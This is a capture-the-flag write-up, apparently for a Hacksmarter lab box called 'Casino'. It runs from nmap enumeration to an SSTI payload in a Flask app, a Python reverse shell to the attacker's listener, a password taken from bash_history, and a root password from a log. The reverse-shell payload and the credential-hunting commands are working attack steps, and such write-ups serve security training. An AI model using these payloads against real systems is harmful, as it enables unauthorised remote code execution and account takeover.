# Casino

Created by: Wallhid3r
Project: Hacksmarter 

# Enumeration

## Nmap

```bash
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 f3:c9:8f:3b:ff:26:67:f9:36:2a:c7:74:ff:4e:f2:47 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFbZ9DoSAMgKMV9gve37U9DElwv6ws19JLCoDiZR3uTsJ6UO90HiSqQBM4YlyR/5CQ8aHsoRphcHjuVQ7lBdgkE=
|   256 6e:43:96:75:97:b6:ac:21:92:5e:6c:20:72:ce:52:de (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGDjGtcfhM73UPRYfxvSv+SR6F8c0j40UD4rOY2S1gFx
80/tcp open  http    syn-ack ttl 61 Werkzeug httpd 3.1.8 (Python 3.10.18)
|_http-title: Did not follow redirect to /login
| http-methods: 
|_  Supported Methods: HEAD GET OPTIONS
|_http-server-header: Werkzeug/3.1.8 Python/3.10.18
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 4.15 (95%), HP P2000 G3 NAS device (93%), Linux 2.6.32 - 3.13 (93%), Linux 5.0 - 5.14 (93%), Linux 5.14 - 6.8 (93%), Linux 3.2 - 4.14 (93%), Linux 4.15 - 5.19 (93%), Linux 2.6.32 - 3.10 (92%), Linux 3.10 - 4.11 (91%), Linux 3.13 - 4.4 (91%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.991%E=4%D=12/23%OT=22%CT=%CU=41979%PV=Y%DS=3%DC=T%G=N%TM=6B2BD7E5%P=x86_64-pc-linux-gnu)
SEQ(SP=105%GCD=1%ISR=10D%TI=Z%CI=Z%TS=21)
SEQ(SP=FD%GCD=1%ISR=105%TI=Z%CI=Z%TS=21)
OPS(O1=M510ST11NW7%O2=M510ST11NW7%O3=M510NNT11NW7%O4=M510ST11NW7%O5=M510ST11NW7%O6=M510ST11)
WIN(W1=F4B3%W2=F4B3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)
ECN(R=Y%DF=Y%T=40%W=F507%O=M510NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)
T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)
IE(R=N)
IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 0.000 days (since Wed Dec 23 15:17:00 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 22/tcp)
HOP RTT       ADDRESS
1   121.10 ms 10.200.0.1
2   ...
3   122.16 ms 10.1.127.226

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 15:17
Completed NSE at 15:17, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 15:17
Completed NSE at 15:17, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 15:17
Completed NSE at 15:17, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.07 seconds
           Raw packets sent: 74 (5.662KB) | Rcvd: 45 (3.990KB)

```

SSH is key based authenticated

## Caido automate

![image.png](image.png)

We can log in

![image.png](image%201.png)

## SSTI

![image.png](image%202.png)

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
 uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

on rev shells we can prompt it by:

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.200.150.46",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")\'').read() }}
```

## Revshell on server

```bash
┌──(kli㉿wallhid3r)-[~/hsm/casino]
└─$ nc -lvnp 4444                           
listening on [any] 4444 ...

connect to [10.200.150.46] from (UNKNOWN) [10.1.127.226] 43986
$ 
$ 

$ $ 

```

We have 2 users

```bash
ls
david  george
$ 

```

## David pass

```bash
ls -ak
.  ..  .bash_history  .bash_logout  .bashrc  .profile  .ssh  user.txt
$ cat .bash_history
cat .bash_history
cd /var/www/app
ls -la
systemctl status gunicorn
python3 -m pip install -r requirements.txt
tail -f /var/log/syslog
cat /etc/netplan/01-netcfg.yaml
uptime
htop
ifconfig
netstat -tulpn
cd /etc/ssh/
cat sshd_config | grep -v '^#'
cd /home/george
ls -la
ssh-keygen -t rsa -b 2048
cat .ssh/id_rsa.pub >> .ssh/authorized_keys
chmod 644 .ssh/id_rsa
sudo systemctl restart ssh
w
whoami
df -h
free -m
su david
DavidPass2026!#
exit
history -c
mysql -u david -p'DavidPass2026!#' -h 127.0.0.1 resort_db
cd /opt/
ls -la
cat /var/log/provisioning.log
echo "Restarting service..."
python3 app.py
ps aux | grep python
curl http://127.0.0.1/api/v1/rooms/status
curl http://127.0.0.1/login
clear
date
ping -c 4 8.8.8.8
dig hacksmarter.sec
cat /etc/hosts
sudo ufw status
traceroute 10.40.0.1
cd ~
ls -la

```

```bash
su david
Password: DavidPass2026!#

david@fdb13b26ee8c:/home/george$ 

```

```bash
david@fdb13b26ee8c:/$ cd ./dockerenv 
cd ./dockerenv
bash: cd: ./dockerenv: No such file or directory
david@fdb13b26ee8c:/$ cat .dockerenv
cat .dockerenv
david@fdb13b26ee8c:/$ cat ./.dockerenv
cat ./.dockerenv
david@fdb13b26ee8c:/$ ./dockerenv
./dockerenv
bash: ./dockerenv: No such file or directory
david@fdb13b26ee8c:/$ cat /var/log/provisioning.log
cat /var/log/provisioning.log
2026-08-01 03:14:02 [INFO] Starting automated cluster provisioning for Hack Smarter World host node...
2026-08-01 03:14:15 [INFO] Configuring network interfaces eth0 (VLAN 402)...
2026-08-01 03:14:22 [INFO] Initializing MariaDB production instance...
2026-08-01 03:14:28 [INFO] Seeding resort guest database tables...
2026-08-01 03:14:30 [SUCCESS] Applied security policy for root access.
2026-08-01 03:14:31 [DEBUG] Saved system root sync credential: R3s0rt_Sup3r_S3cr3t_R00t_2026!
2026-08-01 03:14:35 [INFO] Generating SSH host key certificates...
2026-08-01 03:14:45 [INFO] Deployment completed successfully.
david@fdb13b26ee8c:/$ 

```

# Priviledge escalation to root

```bash
david@fdb13b26ee8c:/$ su root
su root
Password: R3s0rt_Sup3r_S3cr3t_R00t_2026!

root@fdb13b26ee8c:/# ls
ls
app  boot  etc   lib    media  opt   root  sbin  sys  usr
bin  dev   home  lib64  mnt    proc  run   srv   tmp  var
root@fdb13b26ee8c:/# cd /home/root/desktop
cd /home/root/desktop
bash: cd: /home/root/desktop: No such file or directory
root@fdb13b26ee8c:/# ls -al  
ls -al
total 88
drwxr-xr-x   1 root     root     4096 Dec 23 13:59 .
drwxr-xr-x   1 root     root     4096 Dec 23 13:59 ..
-rwxr-xr-x   1 root     root        0 Dec 23 13:59 .dockerenv
drwxrwxrwx   1 www-data www-data 4096 Aug 11 04:46 app
drwxr-xr-x   1 root     root     4096 Aug  9 22:39 bin
drwxr-xr-x   2 root     root     4096 Aug 14  2024 boot
drwxr-xr-x   5 root     root      340 Dec 23 13:59 dev
drwxr-xr-x   1 root     root     4096 Dec 23 13:59 etc
drwxr-xr-x   1 root     root     4096 Dec 23 13:59 home
drwxr-xr-x   1 root     root     4096 Aug  9 22:39 lib
drwxr-xr-x   2 root     root     4096 Jul 21  2025 lib64
drwxr-xr-x   2 root     root     4096 Jul 21  2025 media
drwxr-xr-x   2 root     root     4096 Jul 21  2025 mnt
drwxr-xr-x   2 root     root     4096 Jul 21  2025 opt
dr-xr-xr-x 186 root     root        0 Dec 23 13:59 proc
drwx------   1 root     root     4096 Dec 23 13:59 root
drwxr-xr-x   1 root     root     4096 Dec 23 15:05 run
drwxr-xr-x   1 root     root     4096 Aug  9 22:39 sbin
drwxr-xr-x   2 root     root     4096 Jul 21  2025 srv
dr-xr-xr-x  13 root     root        0 Dec 23 13:59 sys
drwxrwxrwt   1 root     root     4096 Dec 23 13:59 tmp
drwxr-xr-x   1 root     root     4096 Jul 21  2025 usr
drwxr-xr-x   1 root     root     4096 Jul 21  2025 var
root@fdb13b26ee8c:/# cd home
cd home
root@fdb13b26ee8c:/home# ls -al
ls -al
total 16
drwxr-xr-x 1 root   root   4096 Dec 23 13:59 .
drwxr-xr-x 1 root   root   4096 Dec 23 13:59 ..
drwxr-xr-x 2 david  david  4096 Dec 23 13:59 david
drwxr-xr-x 3 george george 4096 Dec 23 13:59 george
root@fdb13b26ee8c:/home# cd ..
cd ..
root@fdb13b26ee8c:/# cd root
cd root
root@fdb13b26ee8c:~# cat root.txt
cat root.txt

```